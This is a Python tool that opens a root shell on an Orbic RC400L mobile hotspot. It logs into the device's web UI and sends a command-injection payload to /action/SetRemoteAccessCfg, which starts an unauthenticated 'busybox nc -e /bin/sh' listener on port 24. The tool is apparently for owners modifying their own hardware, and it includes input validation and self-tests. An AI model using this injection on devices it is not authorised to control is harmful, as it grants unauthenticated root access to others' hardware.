#!/usr/bin/env python3
"""Re-open the RC400L root shell on TCP :24 without the password in argv.

This is the WRITE counterpart to the read-only `orbic-shell.py`. Upstream's
`installer util orbic-start-telnet` performs the same single command injection
(`installer/src/orbic_network.rs`): it authenticates to the stock web UI, then
POSTs a crafted body to `/action/SetRemoteAccessCfg` that starts
`busybox nc -ll -p 24 -e /bin/sh`. The documented re-open command passes the
admin password as `--admin-password <PASS>`, which exposes it in the process
list and shell history. This tool runs the identical injection but reads the
password from orbic-ui-read.py's mode-600 password file (`--password-file PATH`,
else $ORBIC_PASSWORD_FILE, else ~/.claude-secrets/orbic-admin.txt) via
its self-tested login machinery, so the secret never appears in any argv or
transcript.

"WRITE" here means it changes running device state -- it starts a root
listener, which a reboot removes. It is not free of persistent effects: at
least one config change, GetRemoteAccessCfg.telnetd 1 -> 0, is observed to
survive a reboot, and whether anything else is written to flash is still open
(docs/BACKUP-AND-RECOVERY.md step 1, DEVICE-PROFILE.md). It carries no backup
gate only because opening this
shell is the prerequisite for taking the backup (orbic-backup.py) in the first
place (docs/BACKUP-AND-RECOVERY.md step 1).

The `:24` shell is not reboot-persistent, so it must be re-opened after every
device reboot before `orx rescue`, `orx uninstall`, or `orbic-shell.py` can
use it (docs/INSTALL.md, docs/BACKUP-AND-RECOVERY.md).

Usage:
    scripts/orbic-open-shell.py --selftest [--require-upstream]
    scripts/orbic-open-shell.py [--ip 192.168.1.1] [--port 24]
        [--password-file PATH] [--timeout SECONDS]

--timeout bounds each HTTP request to the web UI and the wait for the listener.
"Already open" means only that something accepts TCP connections on the port;
with a --port other than 24 that may be an unrelated service, so it is warned.

The injection payload is upstream's own public exploit string, not a secret.
"""

from __future__ import annotations

import argparse
import importlib.util
import ipaddress
import json
import math
import socket
import sys
import time
from pathlib import Path

# orbic-ui-read.py sits beside this file in the repo working tree.
UI_READ = Path(__file__).resolve().parent / "orbic-ui-read.py"

DEFAULT_IP = "192.168.1.1"
DEFAULT_PORT = 24
USERNAME = "admin"

# Byte-for-byte the body from installer/src/orbic_network.rs (v0.13.0), with the
# port substituted. `_selftest` asserts this still matches that source.
INJECT_TEMPLATE = '{{"password": "\\"; busybox nc -ll -p {port} -e /bin/sh & #"}}'


def _load_ui_read():
    """Import orbic-ui-read.py as a module (its CLI is guarded under __main__)."""
    if not UI_READ.exists():
        raise SystemExit(f"cannot load {UI_READ}: file not found")
    spec = importlib.util.spec_from_file_location("orbic_ui_read", UI_READ)
    if spec is None or spec.loader is None:
        raise SystemExit(f"cannot load {UI_READ}")
    module = importlib.util.module_from_spec(spec)
    # Register before executing so annotation/dataclass resolution can find it.
    sys.modules[spec.name] = module
    spec.loader.exec_module(module)
    return module


def _validate(ip: str, port: int, timeout: float) -> None:
    """Fail closed on bad network arguments before touching the device.

    `--port 0` is the dangerous case: it would authenticate and inject
    `busybox nc -ll -p 0 ...`, spawning an unauthenticated root shell on an
    arbitrary ephemeral port that persists until reboot.
    """
    try:
        # IPv4 only: the unit's interface is IPv4, and orbic-ui-read's Session
        # does not bracket an IPv6 literal (or carry a scope id) in its URLs.
        ipaddress.IPv4Address(ip)
    except ValueError:
        raise SystemExit(f"invalid --ip {ip!r}: not an IPv4 address literal") from None
    # bool is an int subclass: reject it explicitly for programmatic callers.
    if isinstance(port, bool) or not isinstance(port, int) or not 1 <= port <= 65535:
        raise SystemExit(f"invalid --port {port!r}: must be 1..65535")
    if not (math.isfinite(timeout) and timeout > 0):
        raise SystemExit(f"invalid --timeout {timeout}: must be positive and finite")


def port_open(ip: str, port: int, timeout: float = 4.0) -> bool:
    try:
        with socket.create_connection((ip, port), timeout=timeout):
            return True
    except OSError:
        return False


def open_shell(
    ip: str,
    port: int,
    password_file: Path | None,
    timeout: float,
    *,
    ui=None,
    probe_fn=port_open,
    sleep=time.sleep,
) -> int:
    """`ui`, `probe_fn` and `sleep` are injectable so the selftest can drive the
    control flow against a mock Session without a device."""
    _validate(ip, port, timeout)

    # Cap each probe so a dropped SYN cannot burn the whole budget on one try.
    probe = min(timeout, 2.0)
    if probe_fn(ip, port, probe):
        if port != DEFAULT_PORT:
            print(
                f"warning: {ip}:{port} accepts connections, but nothing checks that "
                "it is the root shell (only :24 is the documented listener)",
                file=sys.stderr,
            )
        print(f"ok: {ip}:{port} already open")
        return 0

    if ui is None:
        ui = _load_ui_read()
    pw_path = password_file or ui.DEFAULT_PASSWORD_FILE
    password = ui.read_password(pw_path)  # mode-600 file, never argv
    session = ui.Session(ip, timeout=timeout)
    logged_in = False
    try:
        session.login(USERNAME, password)
        logged_in = True
        body = INJECT_TEMPLATE.format(port=port).encode()
        status, result = session.request("POST", "/action/SetRemoteAccessCfg", body)
        retcode = result.get("retcode") if isinstance(result, dict) else None
        print(f"SetRemoteAccessCfg -> HTTP {status}, retcode {retcode}")
    finally:
        del password
        # Only a session that logged in has anything to log out; after a failed
        # login another request would just wait out a second timeout.
        if logged_in:
            try:
                session.logout()
            except Exception:  # noqa: BLE001, S110 - cleanup must never mask the result
                pass

    if not 200 <= status < 300:
        # Fail fast instead of polling for the whole budget: one quick check in
        # case the injection ran despite the error response.
        if probe_fn(ip, port, probe):
            print(f"ok: {ip}:{port} root shell listener is up (despite HTTP {status})")
            return 0
        print(
            f"error: SetRemoteAccessCfg returned HTTP {status}; :{port} not open",
            file=sys.stderr,
        )
        return 1

    deadline = time.monotonic() + timeout
    while (remaining := deadline - time.monotonic()) > 0:
        if probe_fn(ip, port, min(1.0, max(0.1, remaining))):
            print(f"ok: {ip}:{port} root shell listener is up")
            return 0
        # Never sleep past the deadline.
        sleep(max(0.0, min(0.5, deadline - time.monotonic())))
    print(f"error: {ip}:{port} did not open after injection", file=sys.stderr)
    return 1


def _selftest_flow() -> list[str]:
    """open_shell against a mock ui module: logout only after a successful login,
    fail fast on a non-2xx injection response, success once the port opens."""
    import contextlib
    import io
    import types

    failures: list[str] = []

    def fake_ui(login_ok: bool, http_status: int, calls: list[str]):
        class Session:
            def __init__(self, ip: str, timeout: float = 15.0) -> None:
                calls.append(f"session timeout={timeout}")

            def login(self, username: str, password: str) -> None:
                calls.append("login")
                if not login_ok:
                    raise SystemExit("login failed")

            def request(self, method: str, path: str, body: bytes | None = None):
                calls.append(f"request {path}")
                return http_status, {"retcode": 0}

            def logout(self) -> None:
                calls.append("logout")

        return types.SimpleNamespace(
            DEFAULT_PASSWORD_FILE=Path("/nonexistent"),
            read_password=lambda _p: "fixture",
            Session=Session,
        )

    def run(login_ok: bool, http_status: int, opens_after: int):
        calls: list[str] = []
        probes = {"n": 0}

        def probe(_ip: str, _port: int, _t: float) -> bool:
            probes["n"] += 1
            return probes["n"] > opens_after

        ui = fake_ui(login_ok, http_status, calls)
        out = io.StringIO()
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(out):
            try:
                rc = open_shell(
                    "192.0.2.1",
                    DEFAULT_PORT,
                    None,
                    2.0,
                    ui=ui,
                    probe_fn=probe,
                    sleep=lambda _s: None,
                )
            except SystemExit:
                rc = "SystemExit"
        return rc, calls, probes["n"]

    rc, calls, _ = run(login_ok=False, http_status=200, opens_after=99)
    if rc != "SystemExit" or "logout" in calls:
        failures.append(f"failed login must not log out: {rc} {calls}")
    rc, calls, n = run(login_ok=True, http_status=500, opens_after=99)
    if rc != 1 or n != 2 or "logout" not in calls:
        failures.append(f"HTTP 500 must fail fast after one re-probe: {rc} {n} {calls}")
    rc, calls, _ = run(login_ok=True, http_status=200, opens_after=3)
    if rc != 0 or calls[-1] != "logout" or "session timeout=2.0" not in calls:
        failures.append(f"injection then listener up must succeed: {rc} {calls}")
    rc, calls, _ = run(login_ok=True, http_status=200, opens_after=0)
    if rc != 0 or calls:
        failures.append(f"already-open port must not log in: {rc} {calls}")
    return failures


def _selftest(require_upstream: bool = False) -> int:
    """Offline checks only; never touches a device. With `require_upstream`
    (CI), a missing upstream checkout is a failure rather than a skip, so the
    payload-drift check cannot silently degrade to a no-op."""
    failures = []

    # 1) The payload still matches upstream's exploit string exactly. The Rust
    #    source uses format!'s {{/}} brace escaping; the rendered body (what
    #    reaches the device) collapses those to single braces.
    upstream = UI_READ.parent.parent / "upstream"
    src = upstream / "installer" / "src" / "orbic_network.rs"
    # A checked-out submodule has a `.git` (file or dir); an uninitialised one is
    # an empty directory. Either marker means "populated", independent of which
    # files upstream happens to ship at its root.
    upstream_populated = (upstream / ".git").exists() or (
        upstream.is_dir() and any(upstream.iterdir())
    )
    if require_upstream and not src.exists():
        failures.append(
            f"--require-upstream: {src} is missing "
            f"(submodule {'populated' if upstream_populated else 'not checked out'})"
        )
    elif src.exists():
        text = src.read_text(encoding="utf-8")
        upstream_literal = (
            r'{{"password": "\"; busybox nc -ll -p {TELNET_PORT} -e /bin/sh & #"}}'
        )
        if upstream_literal not in text:
            failures.append(
                "upstream payload changed: orbic_network.rs no longer contains "
                "the expected SetRemoteAccessCfg body"
            )
        upstream_rendered = upstream_literal.replace("{{", "{").replace("}}", "}")
        rendered = INJECT_TEMPLATE.format(port="{TELNET_PORT}")
        if rendered != upstream_rendered:
            failures.append(f"INJECT_TEMPLATE does not match upstream: {rendered!r}")
    elif upstream_populated:
        # Fail closed: the submodule is checked out but the file is gone
        # (upstream renamed/removed it), which defeats the drift check.
        failures.append(f"upstream is populated but {src} is missing")
    else:
        print(f"note: {src} absent (submodule not checked out); payload check skipped")

    # 2) A concrete port renders valid JSON with the listener command.
    body = INJECT_TEMPLATE.format(port=DEFAULT_PORT)
    try:
        parsed = json.loads(body)
    except json.JSONDecodeError as exc:
        failures.append(f"rendered body is not valid JSON: {exc}")
    else:
        if f"nc -ll -p {DEFAULT_PORT} -e /bin/sh" not in parsed.get("password", ""):
            failures.append("rendered body missing the listener command")

    # 3) No password-bearing CLI flag exists.
    parser = _build_parser()
    for action in parser._actions:
        for opt in action.option_strings:
            if "password" in opt and "file" not in opt:
                failures.append(f"password-bearing CLI flag present: {opt}")

    # 4) Argument validation fails closed on the dangerous inputs.
    for ip, port, timeout, why in [
        ("192.168.1.1", 0, 8.0, "port 0"),
        ("192.168.1.1", 70000, 8.0, "port > 65535"),
        ("not-an-ip", 24, 8.0, "hostname ip"),
        ("192.168.1.1", 24, 0.0, "zero timeout"),
        ("192.168.1.1", 24, -1.0, "negative timeout"),
        ("192.168.1.1", 24, float("nan"), "NaN timeout"),
        ("192.168.1.1", 24, float("inf"), "infinite timeout"),
        ("::1", 24, 8.0, "IPv6 literal"),
        ("fe80::1%eth0", 24, 8.0, "scoped IPv6 literal"),
        ("192.168.1.1", True, 8.0, "bool port"),
    ]:
        try:
            _validate(ip, port, timeout)
        except SystemExit:
            pass
        else:
            failures.append(f"_validate accepted bad input: {why}")

    # 5) The orbic-ui-read.py interface this tool depends on is present.
    try:
        ui = _load_ui_read()
    except SystemExit as exc:
        failures.append(f"cannot load orbic-ui-read.py: {exc}")
    else:
        for symbol in ("DEFAULT_PASSWORD_FILE", "read_password", "Session"):
            if not hasattr(ui, symbol):
                failures.append(f"orbic-ui-read.py is missing {symbol}")
        # The real Session must accept the call shapes used here (signature
        # drift would otherwise surface only against a device).
        import inspect

        try:
            session = ui.Session("192.0.2.1", timeout=1.0)
            inspect.signature(session.login).bind(USERNAME, "x")
            inspect.signature(session.request).bind("POST", "/p", b"{}")
            inspect.signature(session.logout).bind()
        except (TypeError, AttributeError) as exc:
            failures.append(f"orbic-ui-read.py Session interface drifted: {exc}")

    # 6) open_shell control flow against a mock Session (no network).
    failures += _selftest_flow()

    for msg in failures:
        print(f"FAIL: {msg}", file=sys.stderr)
    if failures:
        return 1
    print("orbic-open-shell selftest: ok")
    return 0


def _build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--selftest", action="store_true")
    parser.add_argument(
        "--require-upstream",
        action="store_true",
        help="with --selftest: fail (not skip) when the upstream checkout is absent",
    )
    parser.add_argument("--ip", default=DEFAULT_IP)
    parser.add_argument("--port", type=int, default=DEFAULT_PORT)
    parser.add_argument(
        "--password-file",
        type=Path,
        default=None,
        help="mode-600 file holding the admin password (default: orbic-ui-read's)",
    )
    parser.add_argument("--timeout", type=float, default=8.0)
    return parser


def main(argv: list[str]) -> int:
    args = _build_parser().parse_args(argv)
    if args.selftest:
        return _selftest(require_upstream=args.require_upstream)
    return open_shell(args.ip, args.port, args.password_file, args.timeout)


if __name__ == "__main__":
    raise SystemExit(main(sys.argv[1:]))
